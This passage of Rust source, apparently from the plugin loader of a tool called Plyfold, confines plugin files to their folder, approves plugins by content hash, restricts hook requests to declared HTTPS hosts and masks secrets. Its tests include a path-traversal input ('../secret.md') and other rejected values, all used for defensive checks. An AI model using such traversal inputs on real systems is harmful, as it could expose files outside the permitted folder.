        return Err("agents needs 1 to 8 agent names (lowercase letters, digits and hyphens)".into());
    }
    let command = c.command.trim();
    if !command.starts_with('/') || command.len() > 80 || command.contains(['\n', '\r']) {
        return Err("command must be one slash command of at most 80 characters, such as /context".into());
    }
    check_transform(dir, &c.transform).map_err(|e| format!("transform: {e}"))
}

/// The first loaded plugin that reads this agent's context breakdown, with the plugin's folder
pub fn context_for(plugins: &[PluginInfo], agent: &str) -> Option<(PathBuf, ContextSpec)> {
    plugins
        .iter()
        .filter(|p| p.state == PluginState::Loaded)
        .find_map(|p| p.context.iter().find(|c| c.agents.iter().any(|a| a == agent)).map(|c| (PathBuf::from(&p.dir), c.clone())))
}

/// What a context transform returned: `{ used?, size?, rows: [{ id?, name, kind, tokens }] }`
pub fn context_from_transform(v: &Value) -> Result<ContextBreakdown, String> {
    let Some(list) = v.get("rows").and_then(Value::as_array) else {
        return Err("the context transform must return { rows: [...] }".into());
    };
    let text = |x: Option<&Value>, max: usize| x.and_then(Value::as_str).map(|s| s.trim().chars().take(max).collect::<String>()).filter(|s| !s.is_empty());
    let rows: Vec<ContextRow> = list
        .iter()
        .filter_map(|r| {
            let kind = text(r.get("kind"), 16).unwrap_or_else(|| "used".into());
            if !matches!(kind.as_str(), "used" | "free" | "buffer") {
                return None;
            }
            Some(ContextRow {
                id: text(r.get("id"), 40).filter(|id| id.bytes().all(|b| b.is_ascii_lowercase() || b == b'_')),
                name: text(r.get("name"), 80)?,
                kind,
                tokens: r.get("tokens").and_then(Value::as_f64).filter(|n| n.is_finite() && *n >= 0.0)? as u64,
            })
        })
        .take(32)
        .collect();
    if rows.is_empty() {
        return Err("the context transform returned no rows".into());
    }
    let number = |k: &str| v.get(k).and_then(Value::as_f64).filter(|n| n.is_finite() && *n >= 0.0).map(|n| n as u64);
    Ok(ContextBreakdown { rows, used: number("used"), size: number("size") })
}

/// What a command runs after moving into a folder: `cd web && npm test` is `npm test`
fn after_cd(command: &str) -> &str {
    let command = command.trim();
    let Some(rest) = command.strip_prefix("cd").filter(|r| r.starts_with([' ', '\t'])) else {
        return command;
    };
    let rest = rest.trim_start();
    // The folder is one word, which may be quoted or have escaped spaces
    let mut quote = None;
    let mut escaped = false;
    let end = rest.find(|c: char| {
        if escaped {
            escaped = false;
        } else if c == '\\' && quote != Some('\'') {
            escaped = true;
        } else if quote.is_some() {
            if quote == Some(c) {
                quote = None;
            }
        } else if c == '"' || c == '\'' {
            quote = Some(c);
        } else {
            return c.is_whitespace() || matches!(c, '&' | ';' | '|');
        }
        false
    });
    match end {
        Some(at) if at > 0 => rest[at..].trim_start().strip_prefix("&&").map_or(command, after_cd),
        _ => command,
    }
}

/// Whether a report reads this command: the same command, or the command followed by more arguments, also after a `cd`
fn reads_command(rep: &ReportSpec, command: &str) -> bool {
    let command = after_cd(command);
    rep.commands.iter().any(|c| {
        let c = c.trim();
        command == c || command.strip_prefix(c).is_some_and(|rest| rest.starts_with(char::is_whitespace))
    })
}

/// The first loaded plugin report that reads `command`, with the plugin's folder
pub fn report_for(plugins: &[PluginInfo], command: &str) -> Option<(PathBuf, ReportSpec)> {
    plugins
        .iter()
        .filter(|p| p.state == PluginState::Loaded)
        .find_map(|p| p.reports.iter().find(|r| reads_command(r, command)).map(|r| (PathBuf::from(&p.dir), r.clone())))
}

/// Largest file passed to a report transform
const MAX_REPORT_FILE: u64 = 1024 * 1024;

/// A report's files in the session folder: each as text, or null when missing, too large or outside the folder
pub fn report_files(root: &Path, files: &[String]) -> serde_json::Map<String, Value> {
    let root = root.canonicalize().ok();
    files
        .iter()
        .map(|rel| {
            let text = root.as_ref().and_then(|root| {
                let full = root.join(rel).canonicalize().ok()?;
                let meta = std::fs::metadata(&full).ok()?;
                (full.starts_with(root) && meta.is_file() && meta.len() <= MAX_REPORT_FILE).then(|| std::fs::read_to_string(&full).ok()).flatten()
            });
            (rel.clone(), text.map(Value::String).unwrap_or(Value::Null))
        })
        .collect()
}

/// What a report transform returned: `{ passed, failed, skipped?, failures?: [{ name, message?, file?, line? }] }`
pub fn report_from_transform(name: &str, v: &Value) -> Result<CheckReport, String> {
    let count = |k: &str| v.get(k).and_then(Value::as_u64).map(|n| n.min(u64::from(u32::MAX)) as u32);
    let (Some(passed), Some(failed)) = (count("passed"), count("failed")) else {
        return Err("the report transform must return { passed, failed }".into());
    };
    let text = |x: Option<&Value>, max: usize| x.and_then(Value::as_str).map(|s| s.chars().take(max).collect::<String>());
    let failures = v
        .get("failures")
        .and_then(Value::as_array)
        .map(|list| {
            list.iter()
                .filter_map(|f| {
                    Some(ReportFailure {
                        name: text(f.get("name"), 300).filter(|n| !n.trim().is_empty())?,
                        message: text(f.get("message"), 2000),
                        file: text(f.get("file"), 300),
                        line: f.get("line").and_then(Value::as_u64).and_then(|n| u32::try_from(n).ok()),
                    })
                })
                .take(200)
                .collect()
        })
        .unwrap_or_default();
    Ok(CheckReport { name: name.chars().take(80).collect(), passed, failed, skipped: count("skipped").unwrap_or(0), failures })
}

/// A transform is a `.js` file inside the folder
fn check_transform(dir: &Path, rel: &str) -> Result<(), String> {
    if !rel.ends_with(".js") {
        return Err(format!("{rel} is not a .js file"));
    }
    read_inside(dir, rel, plyfold_workflow::MAX_TRANSFORM as u64).map(|_| ())
}

/// A hook's script is a `.js` file inside the folder
fn check_hook_script(dir: &Path, rel: &str) -> Result<(), String> {
    if !rel.ends_with(".js") {
        return Err(format!("{rel} is not a .js file"));
    }
    read_inside(dir, rel, plyfold_workflow::MAX_HOOK as u64).map(|_| ())
}

/// A hook's script, read again when it runs (the folder's hash was checked when the plugin was listed)
pub fn hook_source(dir: &Path, rel: &str) -> Result<String, String> {
    read_inside(dir, rel, plyfold_workflow::MAX_HOOK as u64)
}

/// Run a plugin's transform on `input`, off the async threads
pub async fn run_transform(dir: &Path, rel: &str, input: Value) -> Result<Value, String> {
    let source = read_inside(dir, rel, plyfold_workflow::MAX_TRANSFORM as u64)?;
    tokio::task::spawn_blocking(move || plyfold_workflow::transform(&source, &input, &plyfold_workflow::TransformLimits::default()))
        .await
        .map_err(|e| e.to_string())?
        .map_err(|e| format!("{rel}: {e}"))
}

fn check_url(url: &str) -> Result<(), String> {
    let rest = url.strip_prefix("https://").ok_or_else(|| format!("{url}: only https URLs are allowed"))?;
    let host = rest.split(['/', '?', '#']).next().unwrap_or_default();
    if host.is_empty() || host.contains('@') || url.chars().any(|c| c.is_whitespace() || c.is_control()) {
        return Err(format!("{url}: not a plain https URL"));
    }
    Ok(())
}

fn check_pointer(ptr: &str) -> Result<(), String> {
    if !ptr.is_empty() && !ptr.starts_with('/') {
        return Err(format!("\"{ptr}\" is not a JSON Pointer (it starts with /)"));
    }
    Ok(())
}

/// Lowercase letters, digits and hyphens, 1 to 64 characters, starting with a letter or digit
pub fn valid_name(s: &str) -> bool {
    !s.is_empty() && s.len() <= 64 && s.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-') && s.as_bytes()[0] != b'-'
}

/// A file named by a relative path that stays inside the plugin folder (no `..`, absolute paths or symlinks out)
fn read_inside(dir: &Path, rel: &str, max: u64) -> Result<String, String> {
    let path = Path::new(rel);
    if rel.is_empty() || path.components().any(|c| !matches!(c, Component::Normal(_))) {
        return Err(format!("{rel}: use a relative path inside the plugin folder"));
    }
    let root = dir.canonicalize().map_err(|e| e.to_string())?;
    let full = dir.join(path).canonicalize().map_err(|_| format!("{rel} is missing"))?;
    if !full.starts_with(&root) {
        return Err(format!("{rel} leaves the plugin folder"));
    }
    let meta = std::fs::metadata(&full).map_err(|e| e.to_string())?;
    if !meta.is_file() || meta.len() > max {
        return Err(format!("{rel} is not a file of at most {} KB", max / 1024));
    }
    std::fs::read_to_string(&full).map_err(|_| format!("{rel} is not UTF-8 text"))
}

/// Only `{{args}}`, `{{cwd}}`, `{{branch}}` and `{{profile}}`; anything else in braces is an error
fn check_template(text: &str) -> Result<(), String> {
    let mut rest = text;
    while let Some(start) = rest.find("{{") {
        let after = &rest[start + 2..];
        let end = after.find("}}").ok_or("a {{ is not closed")?;
        let name = after[..end].trim();
        if !VARIABLES.contains(&name) {
            return Err(format!("unknown variable {{{{{name}}}}} (use args, cwd, branch or profile)"));
        }
        rest = &after[end + 2..];
    }
    Ok(())
}

/// What a session gives a template
pub struct TemplateValues<'a> {
    pub args: &'a str,
    pub cwd: &'a str,
    pub branch: &'a str,
    pub profile: &'a str,
}

/// The template with its variables filled in. Values are inserted once; braces inside them are left as they are
pub fn expand(template: &str, v: &TemplateValues) -> String {
    let mut out = String::with_capacity(template.len() + v.args.len());
    let mut rest = template;
    while let Some(start) = rest.find("{{") {
        out.push_str(&rest[..start]);
        let after = &rest[start + 2..];
        let Some(end) = after.find("}}") else {
            out.push_str(&rest[start..]);
            return out;
        };
        out.push_str(match after[..end].trim() {
            "args" => v.args,
            "cwd" => v.cwd,
            "branch" => v.branch,
            "profile" => v.profile,
            _ => "",
        });
        rest = &after[end + 2..];
    }
    out.push_str(rest);
    out
}

/// The prompt template of a loaded plugin's command
pub fn command_template(plugin: &PluginInfo, command: &str) -> Result<String, String> {
    let dir = Path::new(&plugin.dir);
    let raw: Value = serde_json::from_slice(&std::fs::read(dir.join("plugin.json")).map_err(|e| e.to_string())?).map_err(|e| e.to_string())?;
    let rel = raw["commands"]
        .as_array()
        .and_then(|cs| cs.iter().find(|c| c["name"] == command))
        .and_then(|c| c["prompt"].as_str())
        .ok_or_else(|| format!("{command} is not a command of {}", plugin.id))?;
    read_inside(dir, rel, MAX_PROMPT)
}

/// SHA-256 over every file's relative path and content, in path order, then where every link leads
fn folder_hash(dir: &Path) -> Result<String, String> {
    let (mut files, mut links) = (Vec::new(), Vec::new());
    collect(dir, dir, &mut files, &mut links)?;
    files.sort();
    links.sort();
    let mut hasher = Sha256::new();
    let mut total = 0u64;
    for rel in &files {
        let bytes = std::fs::read(dir.join(rel)).map_err(|e| e.to_string())?;
        total += bytes.len() as u64;
        if total > MAX_BYTES {
            return Err("the plugin folder holds more than 4 MB".into());
        }
        hasher.update(rel.as_bytes());
        hasher.update([0]);
        hasher.update((bytes.len() as u64).to_le_bytes());
        hasher.update(&bytes);
    }
    for (rel, target) in &links {
        for part in [rel, target] {
            hasher.update(part.as_bytes());
            hasher.update([0]);
        }
        // No file has this length, so a link never counts the same as a file
        hasher.update(u64::MAX.to_le_bytes());
    }
    Ok(hasher.finalize().iter().map(|b| format!("{b:02x}")).collect())
}

fn collect(root: &Path, dir: &Path, out: &mut Vec<String>, links: &mut Vec<(String, String)>) -> Result<(), String> {
    let named = |rel: &Path| rel.to_string_lossy().replace('\\', "/");
    for entry in std::fs::read_dir(dir).map_err(|e| e.to_string())?.flatten() {
        let path = entry.path();
        let kind = entry.file_type().map_err(|e| e.to_string())?;
        if kind.is_symlink() {
            // Counted by its target only when it stays inside; a link out is refused
            let target = path.canonicalize().map_err(|e| e.to_string())?;
            let Ok(target) = target.strip_prefix(root.canonicalize().map_err(|e| e.to_string())?) else {
                return Err(format!("{} links outside the plugin folder", path.display()));
            };
            links.push((named(path.strip_prefix(root).map_err(|e| e.to_string())?), named(target)));
            continue;
        }
        if kind.is_dir() {
            collect(root, &path, out, links)?;
        } else if kind.is_file() {
            let rel = path.strip_prefix(root).map_err(|e| e.to_string())?;
            out.push(named(rel));
            if out.len() > MAX_FILES {
                return Err("the plugin folder holds more than 200 files".into());
            }
        }
    }
    Ok(())
}

/// A model a provider lists
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct ProviderModel {
    pub id: String,
    pub name: Option<String>,
    /// Effort levels it accepts, when the provider says
    pub efforts: Vec<String>,
}

/// Largest response read from a provider
const MAX_RESPONSE: usize = 1024 * 1024;

/// GET a provider URL with the key as a bearer token. The system curl does the request (no TLS stack is bundled);
/// the key goes in on stdin, never on the command line
pub async fn fetch_json(url: &str, key: &str) -> Result<Value, String> {
    use tokio::io::AsyncWriteExt;
    check_url(url)?;
    if key.contains(['\r', '\n']) {
        return Err("the key contains a line break".into());
    }
    let mut child = plyfold_acp::agent_command("curl")
        .args(["-sS", "-f", "--max-time", "15", "--proto", "=https", "--max-filesize", "1048576", "-H", "@-", "-H", "Accept: application/json", url])
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .kill_on_drop(true)
        .spawn()
        .map_err(|e| format!("curl: {e}"))?;
    let mut stdin = child.stdin.take().ok_or("curl: no stdin")?;
    stdin.write_all(format!("Authorization: Bearer {key}\n").as_bytes()).await.map_err(|e| e.to_string())?;
    drop(stdin);
    let out = tokio::time::timeout(std::time::Duration::from_secs(20), child.wait_with_output())
        .await
        .map_err(|_| "the provider did not answer".to_string())?
        .map_err(|e| e.to_string())?;
    if !out.status.success() {
        let err = String::from_utf8_lossy(&out.stderr);
        return Err(err.trim().trim_start_matches("curl: ").chars().take(300).collect());
    }
    if out.stdout.len() > MAX_RESPONSE {
        return Err("the response is larger than 1 MB".into());
    }
    serde_json::from_slice(&out.stdout).map_err(|e| format!("not JSON: {e}"))
}

/// The keychain account a plugin's secret is kept under. Keyed by the plugin's folder, so a repository plugin that
/// copies another plugin's id cannot read its secrets
pub fn secret_account(dir: &Path, name: &str) -> String {
    let digest = Sha256::digest(dir_key(dir).as_bytes());
    let short: String = digest.iter().take(8).map(|b| format!("{b:02x}")).collect();
    format!("plugin:{short}/{name}")
}

/// Requests one hook run may make
pub const MAX_FETCHES: usize = 20;
/// Largest request body a hook may send
const MAX_REQUEST_BODY: usize = 256 * 1024;

/// What a hook asks `plyfold.fetch` for
#[derive(Debug, Clone, Deserialize)]
pub struct FetchRequest {
    pub url: String,
    #[serde(default = "get")]
    pub method: String,
    #[serde(default)]
    pub headers: serde_json::Map<String, Value>,
    #[serde(default)]
    pub body: Option<String>,
    /// The body was an object, sent as JSON
    #[serde(default)]
    pub json: bool,
}

fn get() -> String {
    "GET".into()
}

/// The host of an https URL, lowercased, when it has no user, port or other surprise
pub fn url_host(url: &str) -> Option<String> {
    let rest = url.strip_prefix("https://")?;
    let host = rest.split(['/', '?', '#']).next()?;
    if host.is_empty() || host.contains(['@', ':', '{', '}', '%', '\\']) || url.chars().any(|c| c.is_whitespace() || c.is_control()) {
        return None;
    }
    Some(host.to_ascii_lowercase())
}

/// Replace each `{{secret:name}}` in `text` with its value. A name the plugin did not declare, or one with no value
/// saved, is an error naming it
pub fn fill_secrets(text: &str, secrets: &std::collections::HashMap<String, String>) -> Result<String, String> {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(start) = rest.find("{{secret:") {
        out.push_str(&rest[..start]);
        let after = &rest[start + "{{secret:".len()..];
        let end = after.find("}}").ok_or("a {{secret:name}} is not closed")?;
        let name = &after[..end];
        let value = secrets.get(name).ok_or_else(|| format!("the secret \"{name}\" is not declared or not set on the Plugins screen"))?;
        out.push_str(value);
        rest = &after[end + 2..];
    }
    out.push_str(rest);
    Ok(out)
}

/// A value for a curl config file, quoted
fn curl_quote(s: &str) -> String {
    let mut out = String::from("\"");
    for c in s.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

/// Make a hook's request: HTTPS to one of `hosts` only, no redirects, secrets filled in by Plyfold. The answer is
/// `{ status, ok, text, json }`, with any secret value in the response replaced by `[secret]`. The request goes
/// to curl as a config on stdin, so neither the URL nor the secrets show on a command line
pub async fn hook_fetch(req: FetchRequest, hosts: &[String], secrets: &std::collections::HashMap<String, String>) -> Result<Value, String> {
    use tokio::io::AsyncWriteExt;
    // A secret may be the whole URL (a webhook); wherever it points, the host must be one the plugin declares. Errors
    // name only the host, never the URL, which may hold a secret
    let url = fill_secrets(&req.url, secrets)?;
    let host = url_host(&url).ok_or("the URL is not a plain https URL (no user, port or spaces)")?;
    if !hosts.contains(&host) {
        return Err(format!("{host} is not one of the hosts this plugin declares ({})", hosts.join(", ")));
    }
    let method = req.method.to_ascii_uppercase();
    if !matches!(method.as_str(), "GET" | "POST" | "PUT" | "PATCH" | "DELETE") {
        return Err(format!("method {method} is not allowed (use GET, POST, PUT, PATCH or DELETE)"));
    }
    if req.headers.len() > 32 {
        return Err("at most 32 headers".into());
    }
    let mut config = format!("url = {}\nrequest = {}\n", curl_quote(&url), curl_quote(&method));
    let mut has_type = false;
    for (name, value) in &req.headers {
        let value = value.as_str().ok_or_else(|| format!("header {name}: the value must be a string"))?;
        if name.is_empty() || !name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-') {
            return Err(format!("header \"{name}\" is not a valid name"));
        }
        if matches!(name.to_ascii_lowercase().as_str(), "host" | "content-length" | "transfer-encoding" | "connection") {
            return Err(format!("header {name} is set by Plyfold"));
        }
        has_type |= name.eq_ignore_ascii_case("content-type");
        let value = fill_secrets(value, secrets)?;
        if value.contains(['\r', '\n']) {
            return Err(format!("header {name} contains a line break"));
        }
        config.push_str(&format!("header = {}\n", curl_quote(&format!("{name}: {value}"))));
    }
    if let Some(body) = &req.body {
        let body = fill_secrets(body, secrets)?;
        if body.len() > MAX_REQUEST_BODY {
            return Err(format!("the body is larger than {} KB", MAX_REQUEST_BODY / 1024));
        }
        if req.json && !has_type {
            config.push_str("header = \"Content-Type: application/json\"\n");
        }
        config.push_str(&format!("data-binary = {}\n", curl_quote(&body)));
    }
    let mut child = plyfold_acp::agent_command("curl")
        .args(["-sS", "--max-time", "15", "--proto", "=https", "--max-redirs", "0", "--max-filesize", "1048576", "-w", "\n%{http_code}", "-K", "-"])
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .kill_on_drop(true)
        .spawn()
        .map_err(|e| format!("curl: {e}"))?;
    let mut stdin = child.stdin.take().ok_or("curl: no stdin")?;
    stdin.write_all(config.as_bytes()).await.map_err(|e| e.to_string())?;
    drop(stdin);
    let out = tokio::time::timeout(std::time::Duration::from_secs(20), child.wait_with_output())
        .await
        .map_err(|_| format!("{host} did not answer"))?
        .map_err(|e| e.to_string())?;
    if !out.status.success() {
        return Err(curl_error(&out.stderr, secrets));
    }
    if out.stdout.len() > MAX_RESPONSE + 8 {
        return Err("the response is larger than 1 MB".into());
    }
    let raw = String::from_utf8_lossy(&out.stdout);
    let (text, code) = raw.rsplit_once('\n').ok_or("curl gave no status")?;
    let status: u16 = code.trim().parse().map_err(|_| "curl gave no status".to_string())?;
    let text = mask_secrets(text, secrets);
    let json = serde_json::from_str::<Value>(&text).unwrap_or(Value::Null);
    Ok(serde_json::json!({ "status": status, "ok": (200..300).contains(&status), "text": text, "json": json }))
}

/// curl's error message for a hook. It can quote what curl was sent, so it is masked like a response, before it is
/// cut short (a secret cut in half would no longer match)
fn curl_error(stderr: &[u8], secrets: &std::collections::HashMap<String, String>) -> String {
    let err = mask_secrets(&String::from_utf8_lossy(stderr), secrets);
    err.trim().trim_start_matches("curl: ").chars().take(300).collect()
}

/// `text` with every secret value of four or more characters replaced by `[secret]`. Longer values go first, so a
/// secret that contains a shorter one is masked whole rather than leaving its tail behind
fn mask_secrets(text: &str, secrets: &std::collections::HashMap<String, String>) -> String {
    let mut values: Vec<&str> = secrets.values().map(String::as_str).filter(|v| v.len() >= 4).collect();
    values.sort_by(|a, b| b.len().cmp(&a.len()).then_with(|| a.cmp(b)));
    let mut text = text.to_string();
    for value in values {
        text = text.replace(value, "[secret]");
    }
    text
}

/// The models in a provider's models response
pub fn read_models(spec: &ModelsSpec, v: &Value) -> Vec<ProviderModel> {
    let (Some(list_ptr), Some(id_ptr)) = (&spec.list, &spec.id) else { return Vec::new() };
    let Some(list) = v.pointer(list_ptr).and_then(Value::as_array) else { return Vec::new() };
    list.iter()
        .filter_map(|m| {
            let id = m.pointer(id_ptr)?.as_str()?.to_string();
            let name = spec.name.as_deref().and_then(|p| m.pointer(p)).and_then(Value::as_str).map(str::to_string);
            let efforts = spec
                .efforts
                .as_deref()
                .and_then(|p| m.pointer(p))
                .and_then(Value::as_array)
                .map(|a| a.iter().filter_map(Value::as_str).map(str::to_string).collect())
                .unwrap_or_default();
            Some(ProviderModel { id, name, efforts })
        })
        .take(500)
        .collect()
}

/// The models a transform returned: `[{ id, name?, efforts? }]`; entries of another shape are skipped
pub fn models_from_transform(v: &Value) -> Result<Vec<ProviderModel>, String> {
    let list = v.as_array().ok_or("the models transform must return an array")?;
    Ok(list
        .iter()
        .filter_map(|m| {
            let id = m.get("id")?.as_str()?.trim();
            if id.is_empty() {
                return None;
            }
            let name = m.get("name").and_then(Value::as_str).map(str::to_string);
            let efforts =
                m.get("efforts").and_then(Value::as_array).map(|a| a.iter().filter_map(Value::as_str).map(str::to_string).collect()).unwrap_or_default();
            Some(ProviderModel { id: id.chars().take(200).collect(), name, efforts })
        })
        .take(500)
        .collect())
}

/// The usage a transform returned: `{ plan?, windows: [{ minutes?, name?, used_percent, resets_at? }] }`
pub fn usage_from_transform(v: &Value) -> Result<crate::quota::QuotaReport, String> {
    let windows = v.get("windows").and_then(Value::as_array).ok_or("the usage transform must return { windows: [...] }")?;
    let windows: Vec<crate::quota::QuotaWindow> = windows
        .iter()
        .filter_map(|w| {
            Some(crate::quota::QuotaWindow {
                minutes: w.get("minutes").and_then(Value::as_u64),
                used_percent: w.get("used_percent")?.as_f64().filter(|n| n.is_finite())?.clamp(0.0, 100.0),
                resets_at: w.get("resets_at").and_then(epoch_ms),
                name: w.get("name").and_then(Value::as_str).map(|s| s.chars().take(80).collect()),
            })
        })
        .take(8)
        .collect();
    let plan = v.get("plan").and_then(Value::as_str).map(|s| s.chars().take(80).collect());
    let status = if windows.is_empty() { crate::quota::QuotaStatus::Unavailable } else { crate::quota::QuotaStatus::Ready };
    Ok(crate::quota::QuotaReport { status, plan, windows })
}

/// The windows in a provider's usage response
pub fn read_usage(spec: &UsageSpec, v: &Value) -> crate::quota::QuotaReport {
    let number = |x: &Value| x.as_f64().or_else(|| x.as_str().and_then(|s| s.trim().parse().ok()));
    let windows: Vec<crate::quota::QuotaWindow> = spec
        .windows
        .iter()
        .filter_map(|w| {
            let used = number(v.pointer(&w.used_percent)?)?;
            Some(crate::quota::QuotaWindow {
                minutes: w.minutes,
                used_percent: used.clamp(0.0, 100.0),
                resets_at: w.resets_at.as_deref().and_then(|p| v.pointer(p)).and_then(epoch_ms),
                name: w.name.clone(),
            })
        })
        .collect();
    let plan = spec.plan.as_deref().and_then(|p| v.pointer(p)).and_then(Value::as_str).map(str::to_string);
    let status = if windows.is_empty() { crate::quota::QuotaStatus::Unavailable } else { crate::quota::QuotaStatus::Ready };
    crate::quota::QuotaReport { status, plan, windows }
}

/// Epoch seconds, epoch milliseconds or an RFC 3339 time, as epoch milliseconds
fn epoch_ms(v: &Value) -> Option<i64> {
    if let Some(n) = v.as_f64() {
        // Seconds until the year 33658; anything larger is already milliseconds
        return Some(if n.abs() < 1e12 { (n * 1000.0) as i64 } else { n as i64 });
    }
    let s = v.as_str()?.trim();
    if let Ok(n) = s.parse::<f64>() {
        return epoch_ms(&Value::from(n));
    }
    s.parse::<jiff::Timestamp>().ok().map(|t| t.as_millisecond())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("plyfold-plugins-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d.canonicalize().unwrap()
    }

    fn plugin(root: &Path, id: &str, manifest: Value, files: &[(&str, &str)]) -> PathBuf {
        let dir = root.join(id);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("plugin.json"), manifest.to_string()).unwrap();
        for (rel, text) in files {
            let p = dir.join(rel);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, text).unwrap();
        }
        dir
    }

    fn notes(id: &str) -> Value {
        serde_json::json!({
            "schema": 1, "id": id, "name": "Release notes",
            "commands": [{ "name": "release-notes", "description": "Draft notes", "hint": "[tag]", "prompt": "prompts/notes.md" }]
        })
    }

    #[cfg(unix)]
    #[test]
    fn where_a_link_leads_is_part_of_what_was_approved() {
        let root = tmp("links");
        let dir = plugin(&root, "notes", notes("notes"), &[("prompts/a.md", "a"), ("prompts/b.md", "b")]);
        let plain = folder_hash(&dir).unwrap();
        let link = dir.join("prompts/notes.md");
        std::os::unix::fs::symlink("a.md", &link).unwrap();
        let approved = folder_hash(&dir).unwrap();
        assert_ne!(approved, plain);
        assert_eq!(approved, folder_hash(&dir).unwrap());
        std::fs::remove_file(&link).unwrap();
        std::os::unix::fs::symlink("b.md", &link).unwrap();
        assert_ne!(approved, folder_hash(&dir).unwrap());
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn loads_user_plugins_and_asks_for_repository_ones() {
        let state = tmp("state");
        let repo = tmp("repo");
        plugin(&user_dir(&state), "notes", notes("notes"), &[("prompts/notes.md", "Notes since {{args}} on {{branch}}")]);
        plugin(&repo_dir(&repo), "notes", notes("notes"), &[("prompts/notes.md", "Repo notes {{args}}")]);
        plugin(&repo_dir(&repo), "team", notes("team"), &[("prompts/notes.md", "Team {{ args }}")]);
        let repos = vec![repo.display().to_string()];

        let found = discover(&state, &repos, &Approvals::default());
        let state_of = |scope: Scope, id: &str| found.iter().find(|p| p.scope == scope && p.id == id).unwrap().state.clone();
        assert_eq!(state_of(Scope::User, "notes"), PluginState::Loaded);
        assert_eq!(state_of(Scope::Repo, "notes"), PluginState::Shadowed);
        assert_eq!(state_of(Scope::Repo, "team"), PluginState::NeedsApproval);

        // Approved for this content only
        let team = found.iter().find(|p| p.id == "team").unwrap();
        let mut approvals = Approvals::default();
        approvals.approved.insert((repos[0].clone(), "team".into(), team.hash.clone()));
        assert_eq!(discover(&state, &repos, &approvals).iter().find(|p| p.id == "team").unwrap().state, PluginState::Loaded);
        std::fs::write(repo_dir(&repo).join("team/prompts/notes.md"), "Changed {{args}}").unwrap();
        assert_eq!(discover(&state, &repos, &approvals).iter().find(|p| p.id == "team").unwrap().state, PluginState::NeedsApproval);

        let user = found.iter().find(|p| p.scope == Scope::User).unwrap();
        let text = command_template(user, "release-notes").unwrap();
        let v = TemplateValues { args: "v1.0 {{cwd}}", cwd: "/w", branch: "main", profile: "claude" };
        assert_eq!(expand(&text, &v), "Notes since v1.0 {{cwd}} on main");
    }

    #[test]
    fn refuses_what_it_cannot_trust_or_read() {
        let root = tmp("invalid");
        let reason =
            |id: &str, manifest: Value, files: &[(&str, &str)]| match load(&plugin(&root, id, manifest, files), Scope::User, None, &Approvals::default()).state
            {
                PluginState::Invalid(r) => r,
                other => panic!("{id}: {other:?}"),
            };
        assert!(reason("newer", serde_json::json!({ "schema": SCHEMA + 1, "id": "newer", "name": "x", "future": true }), &[]).contains("newer Plyfold"));
        assert!(reason("perm", serde_json::json!({ "schema": 1, "id": "perm", "name": "x", "permissions": ["net"] }), &[]).contains("permissions"));
        assert!(reason("other", serde_json::json!({ "schema": 1, "id": "mismatch", "name": "x" }), &[]).contains("folder name"));
        let escape = serde_json::json!({ "schema": 1, "id": "escape", "name": "x", "commands": [{ "name": "a", "prompt": "../secret.md" }] });
        assert!(reason("escape", escape, &[]).contains("relative path"));
        let var = serde_json::json!({ "schema": 1, "id": "var", "name": "x", "commands": [{ "name": "a", "prompt": "a.md" }] });
        assert!(reason("var", var, &[("a.md", "{{env.HOME}}")]).contains("unknown variable"));
        let http = serde_json::json!({ "schema": 1, "id": "http", "name": "x", "providers": [{ "id": "p", "name": "P", "endpoints": { "openai": "http://x.test/v1" } }] });
        assert!(reason("http", http, &[]).contains("https"));
        let family = serde_json::json!({ "schema": 1, "id": "family", "name": "x", "providers": [{ "id": "p", "name": "P", "endpoints": { "gemini": "https://x.test" } }] });
        assert!(reason("family", family, &[]).contains("API family"));
    }

    #[test]
    fn reads_hooks_and_their_permissions() {
        let root = tmp("hooks");
        let manifest = |schema: u32, permissions: Value, hooks: Value| serde_json::json!({ "schema": schema, "id": "lint", "name": "Lint", "permissions": permissions, "hooks": hooks });
        let handler = [("turn.js", "async function handle(event) {}")];
        let hooks = serde_json::json!([{ "on": "turn_end", "script": "turn.js" }, { "on": "before_merge", "script": "turn.js" }]);
        let ok = load(
            &plugin(&root, "lint", manifest(3, serde_json::json!(["git:read", "session:prompt"]), hooks.clone()), &handler),
            Scope::User,
            None,
            &Approvals::default(),
        );
        assert_eq!(ok.state, PluginState::Loaded);
        assert_eq!(ok.permissions, ["git:read", "session:prompt"]);
        assert_eq!(ok.hooks.iter().map(|h| h.on).collect::<Vec<_>>(), [HookEvent::TurnEnd, HookEvent::BeforeMerge]);
        assert!(ok.hooks_enabled);
        let off = Approvals { hooks_off: [ok.dir.clone()].into(), ..Default::default() };
        assert!(!load(Path::new(&ok.dir), Scope::User, None, &off).hooks_enabled);

        let reason =
            |manifest: Value, files: &[(&str, &str)]| match load(&plugin(&root, "lint", manifest, files), Scope::User, None, &Approvals::default()).state {
                PluginState::Invalid(r) => r,
                other => panic!("{other:?}"),
            };
        assert!(reason(manifest(2, serde_json::json!([]), hooks.clone()), &handler).contains("schema 3"));
        assert!(reason(manifest(2, serde_json::json!(["notify"]), serde_json::json!([])), &handler).contains("schema 3"));
        assert!(reason(manifest(3, serde_json::json!(["network"]), hooks.clone()), &handler).contains("not one of"));
        assert!(reason(manifest(3, serde_json::json!(["notify", "notify"]), hooks.clone()), &handler).contains("twice"));
        assert!(reason(manifest(3, serde_json::json!(["notify"]), serde_json::json!([])), &handler).contains("declares neither"));
        let unknown = serde_json::json!([{ "on": "file_saved", "script": "turn.js" }]);
